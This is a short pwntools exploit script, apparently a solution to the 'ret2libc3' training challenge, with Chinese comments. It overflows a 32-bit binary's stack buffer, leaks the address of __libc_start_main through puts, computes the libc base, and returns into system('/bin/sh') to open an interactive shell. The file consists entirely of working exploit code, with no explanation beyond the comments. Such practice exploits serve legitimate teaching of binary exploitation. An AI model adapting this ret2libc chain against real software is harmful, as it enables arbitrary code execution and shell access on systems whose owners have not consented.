from pwn import *

context.arch = 'i386'

elf = ELF('./ret2libc3')
libc = ELF('/usr/lib32/libc.so.6')
p = process('./ret2libc3')

# 第一阶段：泄露 libc 地址
puts_plt = 0x08048460
libc_start_main_got = 0x0804a024
start_addr = 0x080484d0

payload1 = b'A' * 112
payload1 += p32(puts_plt)
payload1 += p32(start_addr)
payload1 += p32(libc_start_main_got)

p.sendline(payload1)
p.recvuntil(b'Can you find it !?')

leaked = p.recvn(4)
libc_start_main_addr = u32(leaked)

# 计算实际地址
libc_base = libc_start_main_addr - libc.symbols['__libc_start_main']
system_addr = libc_base + libc.symbols['system']
binsh_addr = libc_base + next(libc.search(b'/bin/sh\x00'))

print(f'泄露的地址: {hex(libc_start_main_addr)}')
print(f'libc 基址: {hex(libc_base)}')
print(f'system 地址: {hex(system_addr)}')
print(f'/bin/sh 地址: {hex(binsh_addr)}')

# 第二阶段：执行 system("/bin/sh")
payload2 = b'A' * 112
payload2 += p32(system_addr)
payload2 += p32(0xdeadbeef)
payload2 += p32(binsh_addr)

p.sendlineafter(b'Can you find it !?', payload2)
p.interactive()
